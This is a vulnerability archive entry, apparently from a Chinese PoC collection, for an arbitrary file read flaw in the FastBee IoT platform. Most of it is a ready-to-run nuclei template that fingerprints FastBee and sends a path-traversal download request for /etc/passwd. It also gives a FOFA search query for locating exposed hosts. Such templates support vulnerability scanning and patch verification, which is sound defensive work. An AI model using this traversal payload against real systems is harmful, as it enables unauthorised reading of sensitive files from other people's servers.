---
title: 'fastbee-arbitrary-file-read: FastBee - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: fastbee
product: FastBee
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fastbee-arbitrary-file-read.yaml
biupoc_url: https://poc.biu.life/ti/9a_7fueXKVbysLVUSuIH1-Rjoj7e6omt_dtM8vP-H_wJY9xDzUu2iqXyYd4EggLPUnYIRmixeXhfNRrSNRLfxmARJN-0Zs1oU-7Tfh03mYE
references:
- https://s4e.io/tools/fastbee-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://blog.csdn.net/stone/article/details/150477306
---

# fastbee-arbitrary-file-read: FastBee - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9a_7fueXKVbysLVUSuIH1-Rjoj7e6omt_dtM8vP-H_wJY9xDzUu2iqXyYd4EggLPUnYIRmixeXhfNRrSNRLfxmARJN-0Zs1oU-7Tfh03mYE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：FastBee
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Arbitrary file read vulnerability exists in FastBee IoT platform download, which may lead to sensitive information leakage, data theft and other security risks, thus causing serious harm to the system and users.

## PoC

```yaml
id: fastbee-arbitrary-file-read

info:
  name: FastBee - Local File Inclusion
  author: s4e-io
  severity: high
  description: |
    Arbitrary file read vulnerability exists in FastBee IoT platform download, which may lead to sensitive information leakage, data theft and other security risks, thus causing serious harm to the system and users.
  reference:
    - https://blog.csdn.net/weixin_43167326/article/details/141806542
  metadata:
    verified: true
    max-request: 1
    vendor: fastbee
    product: fastbee
    fofa-query: "fastbee"
  tags: fastbee,iot,lfi,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body,"<title>FastBee")'
          - 'status_code == 200'
        condition: and
        internal: true

  - raw:
      - |
        GET /prod-api/iot/tool/download?fileName=/../../../../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0:"

      - type: word
        part: content_type
        words:
          - 'application/octet-stream'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c7e8dff98cb9473148a78491c989c0fe2bbd6d01bfc6e58ff8d10603b22c25b7022100bb117dbc5ecca252f5fca7d7d2d8444d5246472b157b3519bb3d2331aa311b4a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastbee-arbitrary-file-read-fastbee-local-file-inclusion.yaml`](../../pocs/2025/2025_fastbee-arbitrary-file-read-fastbee-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/fastbee-arbitrary-file-read.yaml
- https://s4e.io/tools/fastbee-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://blog.csdn.net/stone/article/details/150477306
